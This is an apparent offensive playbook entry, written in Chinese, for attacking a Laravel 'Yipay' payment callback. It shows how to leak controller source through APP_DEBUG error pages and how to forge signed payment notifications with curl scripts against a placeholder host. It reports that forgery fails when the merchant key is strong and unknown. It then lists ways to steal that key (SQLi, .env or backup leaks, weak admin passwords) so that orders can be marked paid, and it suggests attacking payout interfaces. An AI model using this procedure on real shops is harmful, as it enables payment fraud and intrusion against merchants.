# 自研易支付网关回调：源码泄露 → 强验签判定 → 伪造回调不可行（负性结论）

## 0. 适用与前置
- 目标：Laravel（或 Laravel 派生）站点，支付回调路由形如 `/pay/<channel>/notify_url`（channel 如 yipay）。
- 前置：匿名可访问；最好能自造一张待支付单（站内有匿名下单接口，如 `/buy/{gid}` → `/create-order`）。
- 产出预期：多数情况下结论是「验签为强校验、key 不可得 → 伪造回调不可行」。不要在这条线上反复试签名。

## 1. 生产 APP_DEBUG 泄露支付控制器源码（赢在起跑线）
先判 Laravel + debug 开（响应头 `*_session` / `XSRF-TOKEN`；500 页含 `Illuminate\` / `Whoops` / `Ignition` / `ErrorException`；正文出现 `in file /...php on line N`）。

拿 Pay 控制器源码的可靠手法（任选）：
- a) 数组型参数触发 500（详见同库「Laravel 生产 APP_DEBUG 未关 × 数组参数 → 导出控制器源码」）：对回调/下单接口把请求里的字符串参数改成 x[]=1，触发 Array to string conversion，500 页内嵌「行号 -> 源码行」。
- b) 未捕获异常定位：回调处理里对缺失/异常类型参数（如 trade_no 为空、类型不匹配）的处理分支若抛异常且 debug 开，同样连带回显绝对路径+行号+源码。
- c) 直接搜日志/异常页里的 `app/Http/Controllers/Pay/` 路径，确认控制器文件名后再用 a) 逐行读回。

判据：能读到 `Pay/YipayController.php` 里 notifyUrl 的整段方法体（含验签那行）即成功。

## 2. 从源码读出验签算法（这是判定成败的唯一依据）
本轮实测读到的关键行（同族可直接对照）：
```php
// app/Http/Controllers/Pay/YipayController.php:85
if (!$data['trade_no'] || md5($sign . $payGateway->merchant_pem) != $data['sign']) {
 return 'fail';
}
```
推论：
- `$sign` 是回调参数 `ksort` 后「k=v」拼接（跳过 sign / sign_type / 空值）；
- 最终签名 = `md5(拼接串 . 商户私有key)`，私有 key 来自数据库字段 `pay_gateway.merchant_pem`（epay 商户密钥），**不在前端、不在返回表单**；
- 这是「密钥参与摘要」的标准强校验：无 key 无法构造合法 sign；空 key/任意 key 都不匹配。

对比易支付「可伪造」的典型条件：签名域里含验证者可控字节（如 return_url 走私 trade_status）、pkey 泄露/弱 key、完全不验签、只验子集、金额以回调为准不比对本地单。**本目标一条都不满足**。

## 3. 自造单 + 伪造回调实测（取证闭环）
```bash
H=https://target117.example.com
# 3.1 匿名下单（取 _token 从 /buy/<gid>）
curl -sk -c jar -b jar "$H/buy/23" -o buy.html
TOKEN=$(grep -o 'name="_token" value="[^"]*"' buy.html | sed 's/.*value="//;s/"//')
curl -sk -c jar -b jar -X POST "$H/create-order" \
 -d "_token=$TOKEN&gid=23&email=test@example.com&by_amount=1&payway=14" -D -
# 期望：302 Location: /bill/<订单号>

# 3.2 取真实签名参数集与网关 pid（用于后面伪造时「其余参数逐字照抄」）
curl -sk "$H/pay/yipay/alipay/<订单号>" -o pay.html
# 页面表单里取：action=https://<上游>/xpay/epay/submit.php pid=10333 sign=... sign_type=MD5 type=alipay

# 3.3 伪造回调：空 key 自算 sign（其余参数与真实一致 + 加 trade_no）
CONCAT="money=1&name=<订单号>&out_trade_no=<订单号>&pid=10333&trade_no=TEST20261109&type=alipay"
SIGN=$(printf '%sK' "$CONCAT" | md5sum | awk '{print $1}') # 空 key 时拼接串末尾即 "K" 之后的空
curl -sk "$H/pay/yipay/notify_url?out_trade_no=<订单号>&money=160.9&name=<订单号>&pid=10333&trade_no=TEST20261109&type=alipay&sign=$SIGN&sign_type=MD5"
# 期望：HTTP 200，正文恰为 "fail"

# 3.4 确认订单未被推进
curl -sk "$H/check-order-status/<订单号>"
# 期望：{"msg":"wait....","code":400000}
```
三种伪造一律 200 "fail"，无任何「参数变了返回不同提示 / 状态区别」的 oracle：
- 空 key 自算签名；
- 原样签名重放（把真实 sign 抄到回调）；
- 无 sign / 错 sign / 不存在的 trade_no。

## 4. 判据总结
- 成立（即「可伪造回调置单」）：伪造回调返回 success/OK，且 `check-order-status` 从 wait 变成已支付/已完成。
- 不成立（本条场景）：伪造回调一律 `fail`，订单恒 `{"msg":"wait....","code":400000}` ⇒ 强验签生效，**判定伪造回调不可行**。
- 另记：`/pay/yipay/notify_url` 仅注册 GET（POST 同参数 → 500 MethodNotAllowedHttpException）。属轻微配置缺陷（若将来验签弱化，GET 也能触发），但当前不构成绕过。

## 5. 失败/误判常见原因
1) 以为「回调路由只 GET」是绕过点：通道真正回调通常也是 GET/表单，注册方法不影响验签强度，别当成漏洞。
2) 用前端能看到的 sign 去重放：真实 sign 是「下单支付请求」的签名，不是回调签名（回调另需 trade_no 与 key 参与），重放必 fail。
3) 误把 200 + "fail" 当成「接口通但参数错」继续调参：fail 是统一拒绝语，不存在参数 oracle，继续试是空转。
4) 以为 key 能从页面/JS/返回表单拿到：merchant_pem 在 DB（pay_gateway 表），需要另找 DB 读取/后台/SQLi 才能拿到；拿不到就应止损转面。
5) 生产 APP_DEBUG 泄露本身是 low 级信息泄露（拿到路径/源码/表名字段），价值在于「精确还原签名与风控」，而不是直接拿钱。

## 6. 下一步（拿不到 key 时该转哪）
- 找后台/DB：后台弱口令、/admin 未授权、SQLi、备份文件、.env 泄露 → 读取 `pay_gateway.merchant_pem`；拿到 key 即可用上面同一套 ksort 拼接 + md5(拼接+key) 直接伪造回调置单。
- 若站内存在代付/提现接口，且其调起/审核无强校验，则改打下发面（比回调伪造更接近「资金实际到账」）。
- 订单/凭证面（已支付订单枚举、卡密明文）另见同库独角数卡系列条目。
